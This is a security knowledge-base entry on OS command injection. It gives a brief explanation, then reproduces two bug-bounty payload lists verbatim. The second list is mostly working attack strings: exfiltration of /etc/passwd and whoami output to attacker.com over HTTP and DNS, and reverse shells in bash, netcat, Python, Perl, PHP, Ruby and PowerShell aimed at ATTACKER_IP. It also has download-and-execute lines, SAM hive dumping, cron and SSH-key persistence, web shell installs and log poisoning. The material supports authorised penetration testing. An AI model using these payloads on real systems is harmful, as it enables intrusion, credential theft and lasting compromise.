<!-- status: done -->
## WEB-HUNT-04 · Command Injection {#web-hunt-04}

> **Source — OWASP-Hunting v1.0.2** · repo category `Command-Injection` · group *Injection*. Imported verbatim: description, attack vectors, testing approach and **all payload files** (payloads unmodified). [OWASP-Hunting]
>
> **SRB topic:** [WEB-INJ-05 · OS Command Injection](#web-inj-05)

> ⚠ **Lab / authorised use only — payloads here can modify data, execute code, or disrupt service.** Use non-destructive proofs; never run in production.

### In plain English [SRB]
User input reaches a system shell, so shell metacharacters (`;`, `|`, `` ` ``, `$()`) let you run OS commands on the server.

### Description
Command injection is a cyber attack that involves executing arbitrary commands on a host operating system. This vulnerability occurs when an application passes unsafe user-supplied data to a system shell.

### Common Attack Vectors
- System administration interfaces
- File upload functionality
- Network diagnostic tools (ping, traceroute)
- Backup/restore functions
- Any feature that executes system commands

### Testing Approach
Submit command separators and system commands in input fields to test if the application executes arbitrary commands.

### Payload files — imported verbatim [OWASP-Hunting]

<details class="payloads"><summary><code>argument-injection-payloads.txt</code> — 291 lines [OWASP-Hunting]</summary>

~~~~text
# Argument and Option Injection, Tool Abuse and Environment Payloads
# Use when input is passed as an argument to a fixed command (shell metacharacters are filtered or quoted). Harmless commands only.

# Generic option injection: a value that begins with a dash is parsed as a flag
-h
--help
--version
-v
-- -h
--output=/tmp/arg-marker
-o /tmp/arg-marker
-oarg-marker

# curl: read, write and send options
-K /etc/hostname
--config /etc/hostname
-o /tmp/arg-marker http://oast.example.test/curl
--output /tmp/arg-marker
-T /etc/hostname http://oast.example.test/
--upload-file /etc/hostname http://oast.example.test/
-d @/etc/hostname http://oast.example.test/
--data @/etc/hostname http://oast.example.test/
-F file=@/etc/hostname http://oast.example.test/
-x http://oast.example.test:8080
--proxy http://oast.example.test:8080
-H "X-Arg-Marker: 1" http://oast.example.test/
file:///etc/hostname
gopher://oast.example.test:70/_arg-marker
dict://oast.example.test:11211/stat
{http://oast.example.test/a,http://oast.example.test/b}

# wget: write, execute-adjacent and post options
--post-file=/etc/hostname http://oast.example.test/
--output-document=/tmp/arg-marker http://oast.example.test/wget
-O /tmp/arg-marker http://oast.example.test/wget
--use-askpass=/bin/id
--execute robots=off
-e use_proxy=yes -e http_proxy=oast.example.test:8080
--directory-prefix=/tmp/arg-marker

# tar: checkpoint action and wildcard injection (file names that begin with -- in a directory processed with *)
--checkpoint=1
--checkpoint-action=exec=id
--checkpoint-action=exec=sh\ arg-marker.sh
--to-command=id
--use-compress-program=id
-I id
--rsh-command=id
-T /etc/hostname
--files-from=/etc/hostname
# Create files named: --checkpoint=1  and  --checkpoint-action=exec=sh arg-marker.sh  in a directory that the target archives with "tar cf out.tar *"

# rsync
-e id
-e 'sh -c id'
--rsh=id
--rsync-path=id
-e sh arg-marker.sh
# Wildcard form: files named "-e sh arg-marker.sh" and "arg-marker.sh" in a directory synced with "rsync -t * dest"

# zip / unzip / 7z
-T -TT id
-TT id
-T --unzip-command=id
-aoa
-so
-sccUTF-8
@listfile
-p

# ssh / scp / git over ssh
-oProxyCommand=id
-o ProxyCommand=id
-oProxyCommand="id>/tmp/arg-marker"
-o StrictHostKeyChecking=no -o ProxyCommand=id
-oLocalCommand=id -oPermitLocalCommand=yes
-F /etc/hostname
-i /etc/hostname
-J oast.example.test
-oKnownHostsCommand=id
ssh://-oProxyCommand=id/x
ssh://-oProxyCommand=id%20/x
host-is-an-option -oProxyCommand=id

# git options and URLs
--upload-pack=id
--receive-pack=id
-c core.sshCommand=id
-c core.pager=id
-c protocol.ext.allow=always
--config core.fsmonitor=id
-c core.fsmonitor=id
ext::sh -c id
ext::sh -c "id>&2"
git-upload-pack
ssh://-oProxyCommand=id/repo
https://oast.example.test/repo.git
--template=/tmp/arg-marker
-u id

# find: exec and output flags
-exec id ;
-exec id {} +
-execdir id ;
-ok id ;
-fprint /tmp/arg-marker
-fprintf /tmp/arg-marker %p
-fls /tmp/arg-marker
-newer /etc/hostname
. -name x -exec id ;

# sort / awk / sed / vim / less / man / more / nice / env / xargs / timeout (programs that execute or write)
--compress-program=id
BEGIN{system("id")}
'BEGIN{system("id")}'
e
1e id
s/a/b/e
-e 'system("id")'
-c 'system("id")'
-es
--cmd
:!id
!id
-c ':!id'
--exec id
-I{} id {}
-I % id %
--max-args=1 id
-n1 id
timeout 1 id
nice id
env id
env -S id
-S id
xargs id
-E 'x' id
stdbuf -o0 id
sudo -u root id
nohup id
setsid id
time id
strace -o /tmp/arg-marker id

# nmap / tcpdump / ping / dig / nslookup / whois (network tools that read files or write output)
--script=/tmp/arg-marker.nse
--datadir /tmp/arg-marker
-iL /etc/hostname
-oN /tmp/arg-marker
-oG /tmp/arg-marker
-oX /tmp/arg-marker
-w /tmp/arg-marker
-r /etc/hostname
-z id
-Z root
-G 1 -W 1 -z id
-f /etc/hostname
-k
-e /tmp/arg-marker
-p 1 -T
-A /dev/null
+short -f /etc/hostname
-m /etc/hostname
-h oast.example.test
-p 4343

# Media and document tools: ImageMagick / Ghostscript / ffmpeg / exiftool / pdftk / wkhtmltopdf / libreoffice
push graphic-context viewbox 0 0 640 480 fill 'url(https://oast.example.test/arg-marker.jpg"|id")' pop graphic-context
url(http://oast.example.test/image.png)
ephemeral:/etc/hostname
msl:/tmp/arg-marker.msl
text:/etc/hostname
label:@/etc/hostname
@/etc/hostname
-write /tmp/arg-marker
-write /dev/null
-sDEVICE=ppmraw -sOutputFile=/tmp/arg-marker
-dSAFER
-dNOSAFER
-sOutputFile=%pipe%id
%pipe%id
-i concat:/etc/hostname
-i file:/etc/hostname
-i http://oast.example.test/ffmpeg
-f lavfi -i testsrc
-vf drawtext=textfile=/etc/hostname
-vf "movie=/etc/hostname"
-hide_banner -i /etc/hostname -f null -
-metadata title=arg-marker
-api
-@ /etc/hostname
-if
-tagsFromFile /etc/hostname
-lang
-filename=arg-marker
--enable-local-file-access
--allow /etc
--allow /
--post file=/etc/hostname
--post-file /etc/hostname
--cookie-jar /tmp/arg-marker
--javascript-delay 99999
--run-script
--headless --convert-to pdf --outdir /tmp/arg-marker

# Environment variable and shell-feature injection
LD_PRELOAD=/tmp/arg-marker.so
LD_LIBRARY_PATH=/tmp/arg-marker
BASH_ENV=/tmp/arg-marker
ENV=/tmp/arg-marker
PROMPT_COMMAND=id
PS4='$(id)'
IFS=,
PATH=/tmp/arg-marker:$PATH
SHELLOPTS=xtrace
BASHOPTS=extdebug
NODE_OPTIONS=--require /tmp/arg-marker.js
PYTHONSTARTUP=/tmp/arg-marker.py
PERL5OPT=-Mmarker
PERL5LIB=/tmp/arg-marker
RUBYOPT=-r/tmp/arg-marker
GIT_SSH_COMMAND=id
GIT_EXTERNAL_DIFF=id
GIT_ASKPASS=id
GIT_PAGER=id
EDITOR=id
VISUAL=id
PAGER=id
LESSOPEN=|id %s
LANG=../../tmp/arg-marker
TZ=../../tmp/arg-marker
HTTP_PROXY=http://oast.example.test:8080
http_proxy=http://oast.example.test:8080
HTTPS_PROXY=http://oast.example.test:8080
HOME=/tmp/arg-marker
JAVA_TOOL_OPTIONS=-javaagent:/tmp/arg-marker.jar
_JAVA_OPTIONS=-Dmarker=1
MAVEN_OPTS=-Dmarker=1
GCONV_PATH=/tmp/arg-marker
NLSPATH=/tmp/arg-marker
LOCPATH=/tmp/arg-marker

# Shellshock (CVE-2014-6271 and CVE-2014-7169): header or environment values that begin with a function definition
() { :; }; echo shellshock-marker
() { :;}; echo; echo shellshock-marker
() { _; } >_[$($())] { echo shellshock-marker; }
() { :; }; /bin/sleep 3
User-Agent: () { :; }; echo; echo shellshock-marker
Cookie: () { :; }; echo; echo shellshock-marker
Referer: () { :; }; echo; echo shellshock-marker
Accept: () { :; }; echo; echo shellshock-marker
Host: () { :; }; echo; echo shellshock-marker
() { test; }; echo shellshock-marker
() {:;}; ping -c 1 oast.example.test
() { :; }; curl http://oast.example.test/shellshock

# CGI and legacy scripting arguments
/cgi-bin/test.cgi?arg=-h
/cgi-bin/test.cgi?--help
/cgi-bin/test.cgi?+id
/cgi-bin/test.cgi?-d+allow_url_include=1+-d+auto_prepend_file=php://input
/cgi-bin/php?-s
/cgi-bin/php?%ADs
/cgi-bin/php5?-s
/index.php?-s
/index.php?%ADs

# PowerShell and Windows argument injection
-EncodedCommand
-ExecutionPolicy Bypass
-NoProfile -Command id
-Command "whoami"
/c whoami
/k whoami
cmd /c whoami
cmd.exe /c "whoami & hostname"
powershell -nop -c "whoami"
rundll32.exe url.dll,FileProtocolHandler calc.exe
start /b whoami
%COMSPEC% /c whoami
whoami|hostname
whoami^&hostname
"^&whoami
^"^&^whoami
cmd /v:on /c "set x=whoami&!x!"
for /f %i in ('whoami') do @echo %i
forfiles /p c:\windows\system32 /m cmd.exe /c "cmd /c whoami"
wmic process call create "whoami"
mshta vbscript:Execute("CreateObject(""WScript.Shell"").Run ""whoami"":close")
certutil -urlcache -f http://oast.example.test/arg-marker arg-marker.txt
bitsadmin /transfer j http://oast.example.test/arg-marker C:\Windows\Temp\arg-marker.txt
~~~~

</details>

<details class="payloads"><summary><code>command-injection-payloads.txt</code> — 572 lines [OWASP-Hunting]</summary>

~~~~text
# Command Injection Payloads (2020-2025 Enhanced Bug Bounty Edition)

# ============================
# BASIC COMMAND INJECTION
# ============================

# Command Separators
; ls
| ls
|| ls
& ls
&& ls
`ls`
$(ls)
%0a ls
\n ls

# Chained Commands
; whoami
| whoami
|| whoami
& whoami
&& whoami

# Command Substitution
`whoami`
$(whoami)
;`whoami`
;$(whoami)
$((whoami))

# ============================
# LINUX/UNIX COMMANDS
# ============================

# File Operations
; cat /etc/passwd
| cat /etc/passwd
; cat /etc/shadow
| cat /etc/shadow
; ls -la /
| ls -la /
; head -n 50 /etc/passwd
; tail -n 50 /var/log/auth.log

# System Information
; uname -a
; hostname
; id
; whoami
; pwd
; env
; set
; printenv
; cat /proc/version
; cat /etc/issue
; cat /etc/*-release
; ifconfig
; ip addr
; route -n
; netstat -tulpn
; ps aux
; w
; last

# File Discovery
; find / -name "*.conf" 2>/dev/null
; find / -name "config*" 2>/dev/null
; find / -name "*password*" 2>/dev/null
; find / -perm -4000 2>/dev/null
; locate password
; locate admin
; which gcc
; which python
; which perl

# Reading Sensitive Files
; cat ~/.bash_history
; cat ~/.ssh/id_rsa
; cat ~/.ssh/authorized_keys
; cat /var/www/html/config.php
; cat /var/www/html/wp-config.php
; cat /etc/apache2/apache2.conf
; cat /etc/nginx/nginx.conf
; cat /root/.ssh/id_rsa

# ============================
# WINDOWS COMMANDS
# ============================

# Basic Commands
& dir
| dir
& dir C:\
& type C:\Windows\win.ini
| type C:\boot.ini
& whoami
| net user
& hostname
& ipconfig
& systeminfo

# Windows System Info
& systeminfo
& wmic qfe list
& wmic logicaldisk get caption
& net user
& net localgroup administrators
& net user /domain
& net group /domain
& net group "Domain Admins" /domain
& tasklist
& netstat -ano
& ipconfig /all
& route print
& arp -a

# Windows File Operations
& type C:\Users\Administrator\Desktop\passwords.txt
& dir C:\Users\
& dir C:\inetpub\wwwroot\
& type C:\Windows\System32\drivers\etc\hosts
& reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run
& reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon"

# PowerShell Commands
& powershell Get-Process
& powershell Get-Service
& powershell Get-NetIPConfiguration
& powershell Get-ComputerInfo
& powershell Get-LocalUser
& powershell Get-LocalGroup
& powershell Get-ChildItem C:\ -Recurse -Include *.txt,*.doc,*.pdf -ErrorAction SilentlyContinue
& powershell -c "Get-Content C:\Users\Administrator\Desktop\passwords.txt"

# Windows Credential Dumping
& reg save HKLM\SAM C:\temp\sam.hive
& reg save HKLM\SYSTEM C:\temp\system.hive
& reg save HKLM\SECURITY C:\temp\security.hive

# ============================
# TIME-BASED BLIND INJECTION
# ============================

# Linux
; sleep 5
| sleep 5
|| sleep 5
& sleep 5
&& sleep 5
; sleep 10
`sleep 5`
$(sleep 5)

# Using ping for delay
; ping -c 5 127.0.0.1
| ping -c 10 127.0.0.1
|| ping -c 5 localhost

# Windows
& timeout 5
| timeout 5
& timeout /t 5
& ping -n 5 127.0.0.1
| ping -n 10 127.0.0.1
& ping 127.0.0.1 -n 5 > nul

# ============================
# OUTPUT REDIRECTION & EXFILTRATION
# ============================

# Output to File
; ls > /tmp/output.txt
| ls > /tmp/output.txt
& dir > C:\temp\output.txt
; whoami > /var/www/html/whoami.txt
; cat /etc/passwd > /tmp/passwd.txt

# Append to File
; ls >> /tmp/output.txt
; whoami >> /var/www/html/info.txt

# Error Redirection
; ls 2>&1
; cat /etc/shadow 2>/dev/null
; find / -name "*.conf" 2>/dev/null

# Data Exfiltration via HTTP
; curl http://attacker.com?data=$(whoami)
; wget http://attacker.com/exfil?data=$(cat /etc/passwd | base64)
; curl -d "data=$(cat /etc/passwd)" http://attacker.com/collect
& powershell -c "Invoke-WebRequest -Uri http://attacker.com?data=$(whoami) -Method GET"

# DNS Exfiltration
; nslookup $(whoami).attacker.com
; dig $(whoami).attacker.com
; host $(whoami).attacker.com

# ============================
# ENCODING & OBFUSCATION
# ============================

# URL Encoding
%3B%20whoami
%7C%20whoami
%26%20whoami
%0a%20whoami
%0d%0a%20whoami

# Double URL Encoding
%253B%2520whoami
%257C%2520whoami

# Unicode Encoding
\u003b whoami

# Hex Encoding
\x3b whoami
\x0a whoami

# Octal Encoding
\073 whoami

# ============================
# NEWLINE INJECTION
# ============================

%0a whoami
%0d%0a whoami
\n whoami
\r\n whoami
\r whoami
%0awhoami
%0d%0awhoami

# ============================
# SPACE BYPASS TECHNIQUES
# ============================

# No Space
;cat</etc/passwd
|cat</etc/passwd
{cat,/etc/passwd}
cat${IFS}/etc/passwd
cat$IFS/etc/passwd
cat$IFS$9/etc/passwd
cat${IFS}${PATH%%:*}

# Brace Expansion
{cat,/etc/passwd}
{ls,-la,/}

# Tab Character
cat%09/etc/passwd
cat	/etc/passwd

# Variable Expansion
X=$'cat\x20/etc/passwd'&&$X
IFS=,;`cat<<<cat,/etc/passwd`

# ============================
# FILTER BYPASS TECHNIQUES
# ============================

# Quotes Bypass
c'a't /etc/passwd
c"a"t /etc/passwd
c\at /etc/passwd
/b''i''n/c''at /etc/passwd
/\b\i\n/\c\a\t /etc/passwd

# Wildcards
/???/??t /???/??ss??
/bin/c?t /etc/p?sswd
/bin/ca* /etc/pass*
/b*n/c*t /e*c/p*wd

# Variable Substitution
$PATH
$HOME
$PWD
${PATH:0:1}
echo ${LS_COLORS:0:1}

# Concatenation
ca''t /etc/passwd
c""at /etc/passwd
c\a\t /etc/passwd

# Case Manipulation (Bash)
$(tr "[A-Z]" "[a-z]"<<<"WhOaMi")

# ============================
# COMMAND SUBSTITUTION VARIATIONS
# ============================

`whoami`
$(whoami)
$((whoami))
`echo $(whoami)`
$(echo `whoami`)
a=$(whoami);echo $a
a=`whoami`;echo $a

# ============================
# REVERSE SHELLS (FOR AUTHORIZED TESTING)
# ============================

# Bash Reverse Shell
; bash -i >& /dev/tcp/ATTACKER_IP/PORT 0>&1
| bash -i >& /dev/tcp/ATTACKER_IP/PORT 0>&1
; bash -c 'bash -i >& /dev/tcp/ATTACKER_IP/PORT 0>&1'
; 0<&196;exec 196<>/dev/tcp/ATTACKER_IP/PORT; sh <&196 >&196 2>&196

# NC Reverse Shell
; nc -e /bin/sh ATTACKER_IP PORT
; nc ATTACKER_IP PORT -e /bin/bash
; rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc ATTACKER_IP PORT >/tmp/f

# Python Reverse Shell
; python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("ATTACKER_IP",PORT));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);'
; python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("ATTACKER_IP",PORT));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);'

# Perl Reverse Shell
; perl -e 'use Socket;$i="ATTACKER_IP";$p=PORT;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");};'

# PHP Reverse Shell
; php -r '$sock=fsockopen("ATTACKER_IP",PORT);exec("/bin/sh -i <&3 >&3 2>&3");'

# Ruby Reverse Shell
; ruby -rsocket -e'f=TCPSocket.open("ATTACKER_IP",PORT).to_i;exec sprintf("/bin/sh -i <&%d >&%d 2>&%d",f,f,f)'

# Telnet Reverse Shell
; telnet ATTACKER_IP PORT | /bin/bash | telnet ATTACKER_IP SECOND_PORT

# Windows PowerShell Reverse Shell
& powershell -nop -c "$client = New-Object System.Net.Sockets.TCPClient('ATTACKER_IP',PORT);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"

# Windows CMD Reverse Shell
& powershell IEX(New-Object Net.WebClient).DownloadString('http://ATTACKER_IP/shell.ps1')

# ============================
# REMOTE CODE EXECUTION (RCE)
# ============================

# Download and Execute
; curl http://attacker.com/shell.sh | bash
; wget http://attacker.com/shell.sh -O- | bash
; curl http://attacker.com/exploit.py | python
& certutil -urlcache -split -f http://attacker.com/shell.exe C:\temp\shell.exe
& powershell -c "IEX(New-Object Net.WebClient).DownloadString('http://attacker.com/shell.ps1')"

# Execute In-Memory
; echo "curl http://attacker.com/payload" | bash
& powershell -enc BASE64_ENCODED_COMMAND

# ============================
# SYMBOLIC LINK ATTACKS
# ============================

# Create Symlink to Sensitive Files
; ln -s /etc/passwd /var/www/html/passwd.txt
; ln -s /etc/shadow /tmp/shadow.txt
; ln -s /root/.ssh/id_rsa /var/www/html/key.txt
; ln -s /var/www/html/config.php /tmp/config.txt

# Symlink to Directory
; ln -s /etc/ /var/www/html/etc
; ln -s /root/ /tmp/root
; ln -s / /var/www/html/rootfs

# Symlink Overwrite
; ln -sf /etc/passwd /var/www/html/index.php
; ln -sf /dev/null /var/log/access.log

# Race Condition with Symlink
; ln -s /etc/passwd target && cat target
; ln -s /etc/shadow /tmp/link && cat /tmp/link

# Symlink Arbitrary File Read
; ln -s /etc/passwd public_html/passwd
; ln -s ~/.ssh/id_rsa web/key

# Symlink in Archive Extraction (Zip Slip)
; ln -s /etc/passwd malicious_link
; tar -czf payload.tar.gz malicious_link

# ============================
# BLIND COMMAND INJECTION DETECTION
# ============================

# Time-Based Detection
|| sleep 5
& sleep 5 &
; ping -c 5 127.0.0.1
| timeout 5

# Out-of-Band (OOB) Detection
; curl http://burpcollaborator.net
; wget http://attacker.com/ping
; nslookup attacker.com
; ping attacker.com -c 1
& nslookup attacker.com

# DNS-Based Detection
; nslookup $(whoami).attacker.com
; dig $(whoami).attacker.com
; host $(hostname).attacker.com

# HTTP-Based Detection
; curl http://attacker.com/?id=injection
; wget http://attacker.com/?test=injection

# ============================
# POLYGLOT COMMAND INJECTION
# ============================

test;whoami
test|whoami
test||whoami
test&whoami
test&&whoami
test`whoami`
test$(whoami)
test%0awhoami
test\nwhoami

# ============================
# ADVANCED FILTER BYPASSES (2023-2025)
# ============================

# Whitespace Alternatives
cat</etc/passwd
cat<>/etc/passwd
{cat,/etc/passwd}
X=$'cat\x20/etc/passwd'&&$X

# Null Byte
cat /etc/passwd%00
whoami%00

# Comment Injection
cat /etc/passwd#comment
whoami#comment
cat /etc/passwd//comment

# Using $PATH
${PATH:0:1}bin${PATH:0:1}cat ${PATH:0:1}etc${PATH:0:1}passwd

# Using $HOME
$HOME/../../etc/passwd

# Glob Characters
/???/c?t /???/p?ssw?

# ============================
# WAF/IDS BYPASS
# ============================

# Case Variations
Cat /etc/passwd
CAT /etc/passwd
cAt /etc/passwd

# Using Tabs
cat%09/etc/passwd

# Using Line Feed
cat%0a/etc/passwd

# Combining Techniques
c''a''t${IFS}/e''t''c/p''a''s''s''w''d

# ============================
# CONTEXT-SPECIFIC INJECTIONS
# ============================

# In Email Field
user@domain.com; whoami
user@domain.com| whoami
user@domain.com`whoami`

# In Filename
file.txt; whoami
file.txt| cat /etc/passwd
$(whoami).txt

# In URL
http://example.com/page?id=1; whoami
http://example.com/page?id=1| cat /etc/passwd

# ============================
# CRON JOB INJECTION
# ============================

# Persistent Access
; (crontab -l 2>/dev/null; echo "* * * * * /bin/bash -c 'bash -i >& /dev/tcp/ATTACKER_IP/PORT 0>&1'") | crontab -
; echo "* * * * * curl http://attacker.com/shell.sh | bash" | crontab -

# ============================
# SSH KEY INJECTION
# ============================

# Add SSH Key for Persistence
; echo "ssh-rsa ATTACKER_PUBLIC_KEY" >> ~/.ssh/authorized_keys
; mkdir -p ~/.ssh && echo "ssh-rsa ATTACKER_PUBLIC_KEY" >> ~/.ssh/authorized_keys && chmod 600 ~/.ssh/authorized_keys

# ============================
# BACKDOOR INSTALLATION
# ============================

# Web Shell Upload
; curl http://attacker.com/shell.php -o /var/www/html/shell.php
; wget http://attacker.com/backdoor.php -O /var/www/html/bd.php

# Binary Download and Execute
; curl http://attacker.com/backdoor -o /tmp/bd && chmod +x /tmp/bd && /tmp/bd
; wget http://attacker.com/malware -O /tmp/malware && chmod +x /tmp/malware && /tmp/malware &

# ============================
# PRIVILEGE ESCALATION CHECKS
# ============================

# SUID Binaries
; find / -perm -4000 -type f 2>/dev/null
; find / -perm -u=s -type f 2>/dev/null

# Sudo Permissions
; sudo -l
; cat /etc/sudoers

# Writable Files
; find / -writable -type f 2>/dev/null
; find / -perm -222 -type f 2>/dev/null

# ============================
# LOG POISONING
# ============================

# Apache/Nginx Log Poisoning
; echo "<?php system(\$_GET['cmd']); ?>" >> /var/log/apache2/access.log
; echo "<?php system(\$_GET['cmd']); ?>" >> /var/log/nginx/access.log

# ============================
# ENVIRONMENT VARIABLE MANIPULATION
# ============================

; export PATH=/tmp:$PATH
; echo $PATH
; printenv

# ============================
# MODERN TECHNIQUES (2024-2025)
# ============================

# Abusing Built-in Features
; source <(curl -s http://attacker.com/script.sh)
; eval "$(curl -s http://attacker.com/cmd.txt)"

# JavaScript Command Injection (Node.js)
; node -e "require('child_process').exec('whoami')"

# Using Alternative Shells
; sh -c whoami
; bash -c whoami
; zsh -c whoami
; ksh -c whoami

# Exploiting Interpreters
; python -c "import os;os.system('whoami')"
; perl -e 'system("whoami")'
; ruby -e 'system("whoami")'
~~~~

</details>

### Sources
OWASP-Hunting v1.0.2 — repo category `Command-Injection` (README + argument-injection-payloads.txt, command-injection-payloads.txt), MIT-licensed. Cross-ref: WEB-INJ-05 · OS Command Injection.
